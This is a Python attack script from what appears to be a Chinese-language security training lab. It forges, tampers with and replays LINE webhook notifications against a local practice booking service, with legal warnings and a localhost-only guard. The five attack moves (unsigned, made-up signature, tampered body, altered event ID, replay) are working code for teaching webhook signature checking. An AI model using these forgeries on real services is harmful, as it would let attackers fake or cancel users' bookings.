"""【法律提醒】未經授權入侵或干擾別人的電腦系統，在台灣觸犯刑法第 36 章「妨害電腦使用罪」。
這裡的攻擊只能打自己電腦上的練習目標；就算是公司自己的系統，也要先取得書面授權、約定範圍和時間。

偽造 webhook 的攻擊腳本：假冒 LINE 送通知給系統。同一支腳本打漏洞版和防護版。
攻擊者不知道頻道密鑰（這支腳本不可以 import 它）；手上只有一則「攔截到的合法通知」（內容和簽章，
例如從外洩的紀錄檔拿到），以及 LINE 公開文件寫的通知格式。
用法（只能打本機，其他位址會拒絕執行）：
    uv run python -m app.units.u02_webhook.attack --target http://127.0.0.1:8021
"""
import argparse
import base64
import json
import sys
from dataclasses import dataclass

from app.fake_data import FAKE_INTERCEPTED_SIGNATURE, FAKE_INTERCEPTED_WEBHOOK
from app.legal import LEGAL_NOTICE
from app.safety.localhost import Unreachable, UnsafeTarget, check_target, safe_client

SIGNATURE_HEADER = "X-Line-Signature"  # pragma: no mutate（HTTP 標頭不分大小寫）
# 自己編的事件編號：隨便編，只要和攔截到的那則不一樣
FORGED_EVENT_IDS = tuple(f"01FORGED{n:019d}" for n in (1, 2, 3))  # pragma: no mutate
MADE_UP_SIGNATURE = base64.b64encode(b"made-up-signature-0123456789abcdef").decode()


@dataclass(frozen=True)
class Outcome:
    move: str
    succeeded: bool
    detail: str


def intercepted_with(change) -> bytes:
    """把攔截到的合法通知改掉一處（change 負責改），簽章沿用原本的。"""
    payload = json.loads(FAKE_INTERCEPTED_WEBHOOK)
    change(payload["events"][0])
    # 和 LINE 送來的一樣：中文不轉成跳脫碼、逗號冒號後面不空格（改成 None 也一樣是「不轉」）
    return json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode()  # pragma: no mutate


def forged(text: str, event_id: str) -> bytes:
    """照攔截到的通知的格式，自己編一則「家屬甲傳了某句話」的新通知（新的事件編號）。"""
    def change(event):
        event["webhookEventId"] = event_id
        event["message"]["text"] = text
    return intercepted_with(change)


def send(client, body: bytes, signature: str | None):
    headers = {} if signature is None else {SIGNATURE_HEADER: signature}
    return client.post("/webhook", content=body, headers=headers)


def _message(response) -> str:
    body = response.json()
    return body.get("訊息", str(response.status_code)) if isinstance(body, dict) else str(response.status_code)


def judge(move: str, response, done: str) -> Outcome:
    """系統回 200 而且照做了（訊息以 done 開頭）就是攻擊成功。"""
    message = _message(response)
    if response.status_code == 200 and message.startswith(done):
        return Outcome(move, True, f"攻擊成功，系統照做了（{message}）")
    return Outcome(move, False, f"被擋下（{message}）")


def forge_unsigned(client) -> Outcome:
    body = forged("預約 2026-12-24 居家服務", FORGED_EVENT_IDS[0])
    return judge("不附簽章，假冒 LINE 送預約", send(client, body, None), "已預約")


def forge_made_up(client) -> Outcome:
    body = forged("預約 2026-12-25 居家服務", FORGED_EVENT_IDS[1])
    return judge("自己亂編簽章", send(client, body, MADE_UP_SIGNATURE), "已預約")


def tamper_text(client) -> Outcome:
    body = intercepted_with(lambda event: event["message"].update(text="取消全部預約"))
    return judge("改掉攔截到的通知內容，沿用原簽章", send(client, body, FAKE_INTERCEPTED_SIGNATURE), "已取消")


def tamper_event_id(client) -> Outcome:
    body = intercepted_with(lambda event: event.update(webhookEventId=FORGED_EVENT_IDS[2]))
    return judge("改掉攔截到的通知的事件編號，沿用原簽章", send(client, body, FAKE_INTERCEPTED_SIGNATURE), "已預約")


def replay(client) -> Outcome:
    """練習目標剛啟動時還沒收過這則通知：先送一次當作 LINE 原本送的那一次，再原封不動重送。"""
    for _ in range(2):
        response = send(client, FAKE_INTERCEPTED_WEBHOOK.encode(), FAKE_INTERCEPTED_SIGNATURE)
    return judge("攔截到的通知原封不動重送", response, "已預約")


MOVES = (forge_unsigned, forge_made_up, tamper_text, tamper_event_id, replay)


def describe(outcome: Outcome) -> str:
    return f"{'💥' if outcome.succeeded else '🛡️'} {outcome.move}：{outcome.detail}"


def main(argv: list[str] | None = None, out=print) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)  # 練習目標的網址，例如 http://127.0.0.1:8021
    args = ap.parse_args(argv)
    out(LEGAL_NOTICE)
    try:
        check_target(args.target)
    except UnsafeTarget as e:
        out(f"拒絕執行：{e}")
        return 2
    try:
        with safe_client(args.target) as client:
            for move in MOVES:
                out(describe(move(client)))
    except Unreachable:
        out(f"連不上練習目標 {args.target}：請先啟動本機練習環境（docker compose up -d）")
        return 3
    return 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")  # Windows 的命令列預設不是 UTF-8
    sys.exit(main())
